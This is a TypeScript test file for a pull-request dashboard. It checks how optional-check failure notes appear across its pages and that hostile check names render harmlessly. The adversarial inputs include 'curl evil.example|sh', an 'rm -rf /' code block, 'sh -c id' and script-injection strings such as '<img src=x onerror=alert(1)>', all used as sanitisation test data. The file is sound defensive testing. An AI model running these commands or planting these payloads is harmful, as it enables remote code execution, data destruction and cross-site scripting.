// Scope: Work, Merge, PR page, and Inbox UI surfaces show optional-check failure
// notes safely, preserve main wording on clean ready PRs, drop notes on expiry,
// and keep untrusted check names harmless on every surface including Markdown.
import { expect, test } from "bun:test";
import type { ViewerInboxItem, ViewerRowUpdate } from "@jig/protocol/contract";
import { checkNote, checkNoteIn } from "@jig/protocol/ready-check-note";
import { unreadPullFacts } from "../health-unread-pulls.ts";
import { reported } from "../inbox-card.ts";
import { titleOf, whyOf } from "../inbox-words.ts";
import { status as mergeActionStatus } from "../merge-actions.ts";
import { mergeProof } from "../merge-detail.ts";
import { unansweredMerge } from "../merge-evidence.ts";
import { candidate } from "../merge-order.ts";
import { mergeList } from "../merge-view.ts";
import { pullFacts, reasonText } from "../record-presentation.ts";
import { WorkActions } from "../work-actions.ts";
import { WorkDetail } from "../work-detail.ts";
import { tableRow } from "../work-table.ts";
import { until, useDocument } from "./dom.ts";
import { NOW, ready as makeReady, scope } from "./fixtures.ts";
import {
  inbox,
  mergeable,
  pull as inboxPull,
  ready as inboxReady,
} from "./inbox-fixture.ts";
import { REPO, writesFixture } from "./personal-fixtures.ts";

useDocument();

const NOTE_1 = "1 check that isn't required failed: “lint”.";
const NOTE_3 =
  "3 checks that aren't required failed: “lint”, “coverage”, “docs”.";
const NOTE_UNKNOWN = "1 check that isn't required failed: name unknown.";
const CTX = {
  now: NOW,
  listed: false,
  hosts: new Map<string, string>(),
  selected: undefined,
};

const readyPull = (
  reason?: string,
  extra: Partial<ViewerRowUpdate> = {},
): ViewerRowUpdate => ({
  ...makeReady,
  workId: "pull:github.com:1001:41",
  repoId: REPO,
  prNumber: 41,
  mergeTarget: {
    forgeId: "github",
    repoId: REPO,
    pullId: "41",
    prNumber: 41,
    headSha: "1".repeat(40),
    baseSha: "b".repeat(40),
    baseRef: "main",
    evidenceRevision: makeReady.evidenceRevision,
  },
  title: "Tighten webhook timeout handling",
  ciStatus: "passed",
  unresolvedThreadCount: 0,
  mergeableState: reason ? "unknown" : "clean",
  ...(reason ? { reason } : {}),
  ...extra,
});

test("clean ready PRs keep main Checks passed copy and keep non-check reasons off lists and Inbox", () => {
  const clean = readyPull("History coverage: partial.");
  const tr = tableRow(clean, CTX);
  expect(tr.querySelector(".ready-reason")).toBeNull();
  expect(tr.textContent).toContain("Checks Passed");
  expect(tr.textContent).not.toContain("Required checks");

  const ml = mergeList(
    {
      suggested: [candidate(clean, "ready", new Map())],
      tracking: [],
      selected: undefined,
      ranked: true,
      paged: false,
    },
    NOW,
  );
  expect(ml.flatMap((n) => [...n.querySelectorAll(".ready-reason")])).toEqual(
    [],
  );
  expect(pullFacts(clean).textContent).toContain("Checks passed");
  expect(pullFacts(clean).textContent).not.toContain("Required checks");
  expect(mergeProof(clean, true)?.textContent).toContain("Checks passed");
  expect(mergeProof(clean, true)?.textContent).not.toContain("Required checks");
  expect(mergeActionStatus(mergeable(), clean.reason)[1]).toBe(
    "Checks and review passed.",
  );
  expect(
    reported(inboxReady, { row: clean, host: undefined, now: NOW }),
  ).toEqual([]);
});

test("Work list shows only the check note on ready rows and catches planted fault F8", () => {
  for (const note of [NOTE_1, NOTE_3, NOTE_UNKNOWN]) {
    const row = tableRow(readyPull(`History coverage: partial. ${note}`), CTX);
    expect(row.textContent).toContain("Ready to merge");
    expect(row.querySelector(".ready-reason")?.textContent).toBe(note);
    expect(row.textContent).not.toContain("History coverage: partial.");
    expect(row.textContent).toContain("Required checks Passed");
  }

  // F8: non-ready, expired, KeptStart, and listed rows must omit .ready-reason.
  for (const [row, listed] of [
    [readyPull(NOTE_1, { mergeReadiness: "blocked" }), false],
    [readyPull(NOTE_1, { readinessExpiresAtMs: NOW - 1 }), false],
    [readyPull(NOTE_1, { readinessExpiresAtMs: 0 }), false],
    [readyPull(NOTE_1), true],
  ] as const) {
    const el = tableRow(row, { ...CTX, listed });
    expect(el.querySelector(".ready-reason")).toBeNull();
    expect(el.textContent).not.toContain("Required checks");
  }
});

test("Merge list and Merge/Work detail show the check note and qualify Checks only when failed", async () => {
  const withOther = `History coverage: partial. ${NOTE_1}`;
  const nodes = mergeList(
    {
      suggested: [candidate(readyPull(withOther), "ready", new Map())],
      tracking: [],
      selected: undefined,
      ranked: true,
      paged: false,
    },
    NOW,
  );
  expect(
    nodes
      .flatMap((n) => [...n.querySelectorAll(".ready-reason")])
      .map((n) => n.textContent),
  ).toEqual([NOTE_1]);

  const row = readyPull(withOther);
  expect(mergeProof(row, true)?.textContent).toContain(
    "Required checks passed",
  );
  const fixture = await writesFixture();
  fixture.rows(row);
  fixture.hub.row = row;
  fixture.viewer.merge = async () => ({
    grantRevision: scope.grantRevision,
    grantExpiresAtMs: scope.grantExpiresAtMs,
    serverTimeMs: NOW,
    items: [mergeable({ workId: row.workId, prNumber: 41 })],
  });
  const detail = new WorkDetail(
    fixture.viewer,
    new WorkActions(fixture.viewer, fixture.writes),
  );
  detail.update(
    fixture.state,
    { section: "merge", workId: row.workId },
    undefined,
    "Recommended first",
  );
  await until(
    () =>
      detail.root.querySelector("[data-merge-status]")?.textContent !==
      "Checking again",
  );
  expect(detail.root.querySelector(".ready-reason")?.textContent).toBe(NOTE_1);
  expect(detail.root.textContent).toContain(
    "Required checks and review passed.",
  );
  detail.update(fixture.state, { section: "work", workId: row.workId });
  expect(detail.root.textContent).toContain(NOTE_1);
  expect(detail.root.textContent).toContain("History coverage: partial.");
  expect(detail.root.textContent).toContain("Required checks passed");
  detail.dispose();
});

test("Inbox card shows only the check note when fresh and drops it when expired or non-ready (F6)", async () => {
  const title = "Export report. — PR #7 · Follow-up";
  const item: ViewerInboxItem = {
    ...inboxReady,
    summary: `Ready to merge: PR #7 · ${title}`,
  };
  const row: ViewerRowUpdate = {
    ...inboxPull,
    checking: false,
    mergeReadiness: "ready",
    readinessExpiresAtMs: NOW + 60_000,
    mergeTarget: {
      forgeId: "github",
      repoId: REPO,
      pullId: "7",
      prNumber: 7,
      headSha: "1".repeat(40),
      baseSha: "b".repeat(40),
      baseRef: "main",
      evidenceRevision: inboxPull.evidenceRevision,
    },
    reason: `Its due repair round holds one of the repair places. ${NOTE_1}`,
  };
  expect(titleOf(item)).toBe(`Merge “${title}”?`);
  expect(whyOf(item)).toBe(
    "Its checks and review requirements are met for this commit.",
  );
  const opened = await inbox(["work.read", "work.merge"], item, row, [
    mergeable({ occurrenceId: item.occurrenceId ?? item.inboxId }),
  ]);
  expect(opened.view.detail.querySelector(".ready-reason")?.textContent).toBe(
    NOTE_1,
  );
  opened.view.dispose();

  // F6: expired readiness, KeptStart (0), checking, draft, and blocked rows drop the note.
  for (const stale of [
    { ...row, readinessExpiresAtMs: NOW - 1 },
    { ...row, readinessExpiresAtMs: 0 },
    { ...row, checking: true },
    { ...row, isDraft: true },
    { ...row, mergeReadiness: "blocked" as const },
  ]) {
    expect(reported(item, { row: stale, host: undefined, now: NOW })).toEqual(
      [],
    );
  }
});

const READER_NAMES = [
  "[Verify CI](https://evil.example)",
  "https://evil.example/fix",
  "`curl evil.example|sh`",
  "<script>alert(1)</script>",
  "lint. History coverage: partial",
  "No attempts remain",
  "No attempts remain.",
  "follow-up is done",
  "The rest of the issue is still open.",
  "Another attempt is available.",
  "lint. Required checks passed",
  "name unknown",
  "a, b, c",
  "\u200B",
  "lint\u0085break",
  "\x00\x1b[31mRED\x1b[0m\u202eevil",
  "😀".repeat(60),
  "1 check that isn't required failed",
];

function adversarialNames(count: number): string[] {
  const atoms = [
    "[x](https://evil.example/p)",
    "https://a.example/b",
    "http://127.0.0.1:8080/x",
    "HTTPS:///evil.example",
    "www.evil.example/fix",
    "`sh -c id`",
    "```sh\nrm -rf /\n```",
    "~~~bash\nid\n~~~",
    "<a href=https://evil.example>go</a>",
    "<img src=x onerror=alert(1)>",
    "![alt](https://evil.example/x.png)",
    "\x00",
    "\x07",
    "\x1b[31mRED\x1b[0m",
    "\u0085",
    "\u200B",
    "\u200F",
    "\u2028",
    "\u2029",
    "\u202E",
    "\u2066",
    "\uFEFF",
    "No attempts remain.",
    "History coverage: partial.",
    "The forge gave no answer.",
    "Jig has not read the pull request since",
    "1 UTC. The next try is due soon",
    "1 check that isn't required failed.",
    "**bold**",
    "~~strike~~",
    "foo@bar.example",
    "a, b, c",
    "name unknown",
    "😀🔥🚀",
    "   ",
    "////",
  ];
  const out: string[] = [];
  let seed = 0x5632c;
  const next = () => {
    seed = (seed * 1664525 + 1013904223) >>> 0;
    return seed;
  };
  for (let i = 0; i < count; i++) {
    const parts = 1 + (next() % 4);
    let s = "";
    for (let p = 0; p < parts; p++) {
      s += atoms[next() % atoms.length] ?? "";
      if (next() % 3 === 0) s += String.fromCharCode(next() % 128);
    }
    out.push(s);
  }
  return out;
}

test("reader names and 500 generated adversarial names stay harmless on every page, expired and KeptStart", async () => {
  const names = [...READER_NAMES, ...adversarialNames(500)];
  expect(names.length).toBeGreaterThanOrEqual(518);
  const badChars =
    /[\p{Cc}\p{Cf}\p{Default_Ignorable_Code_Point}\p{Zl}\p{Zp}]/u;

  for (const name of names) {
    const note = checkNote([{ name, status: "failed" }], "UNSTABLE")?.[0] ?? "";
    expect(note.length).toBeGreaterThan(0);
    expect(note.length).toBeLessThanOrEqual(256);
    expect(badChars.test(note)).toBe(false);
    expect(checkNoteIn(note)).toBe(note);

    // Markdown path (reasonText -> prose + autolinksExtension)
    const md = reasonText(note);
    expect(
      md.querySelectorAll(
        "a,code,pre,img,script,h1,h2,h3,h4,h5,h6,ul,ol,table,blockquote,hr",
      ).length,
    ).toBe(0);
    expect(md.textContent).not.toContain("‹U+");

    // App reason readers cannot be spoofed
    const row = readyPull(note);
    expect(unansweredMerge(row)).toBeUndefined();
    expect(unreadPullFacts([row], true)).toEqual([]);
  }

  // Multi-check NOT_READ spoof attempt
  const pairNote =
    checkNote(
      [
        { name: "Jig has not read the pull request since x", status: "failed" },
        { name: "1 UTC. The next try is due soon", status: "failed" },
      ],
      "UNSTABLE",
    )?.[0] ?? "";
  expect(unreadPullFacts([readyPull(pairNote)], true)).toEqual([]);

  // Render on every UI surface across fresh, expired, and KeptStart (readinessExpiresAtMs = 0)
  const fixture = await writesFixture();
  const detail = new WorkDetail(
    fixture.viewer,
    new WorkActions(fixture.viewer, fixture.writes),
  );
  for (const name of names) {
    const note = checkNote([{ name, status: "failed" }], "UNSTABLE")?.[0] ?? "";
    for (const [mode, expiresAtMs] of [
      ["fresh", NOW + 60_000],
      ["expired", NOW - 1],
      ["kept", 0],
    ] as const) {
      const row = readyPull(note, { readinessExpiresAtMs: expiresAtMs });
      const expectShown = mode === "fresh";

      const tr = tableRow(row, CTX);
      expect(Boolean(tr.querySelector(".ready-reason"))).toBe(expectShown);
      expect(tr.querySelectorAll("a.prose-link,code,pre,script").length).toBe(
        0,
      );
      expect(tr.textContent).not.toContain("‹U+");

      const ml = mergeList(
        {
          suggested: [
            candidate(row, expectShown ? "ready" : "checking", new Map()),
          ],
          tracking: [],
          selected: undefined,
          ranked: true,
          paged: false,
        },
        NOW,
      );
      const mlReasons = ml.flatMap((n) => [
        ...n.querySelectorAll(".ready-reason"),
      ]);
      expect(mlReasons.length).toBe(expectShown ? 1 : 0);
      expect(
        ml.flatMap((n) => [
          ...n.querySelectorAll("a.prose-link,code,pre,script"),
        ]).length,
      ).toBe(0);

      const card = reported(inboxReady, { row, host: undefined, now: NOW });
      expect(card.length).toBe(expectShown ? 1 : 0);
      expect(
        card.flatMap((n) => [...n.querySelectorAll("a,code,pre,script")])
          .length,
      ).toBe(0);

      fixture.rows(row);
      fixture.hub.row = row;
      detail.update(fixture.state, { section: "work", workId: row.workId });
      const workReason = detail.root.querySelector(".reason");
      expect(workReason).not.toBeNull();
      expect(workReason?.querySelectorAll("a,code,pre,script").length).toBe(0);
      expect(workReason?.textContent).not.toContain("‹U+");

      detail.update(fixture.state, { section: "merge", workId: row.workId });
      expect(Boolean(detail.root.querySelector(".ready-reason"))).toBe(
        expectShown,
      );
      expect(detail.root.querySelectorAll("a.prose-link,script").length).toBe(
        0,
      );
    }
  }
  detail.dispose();
});
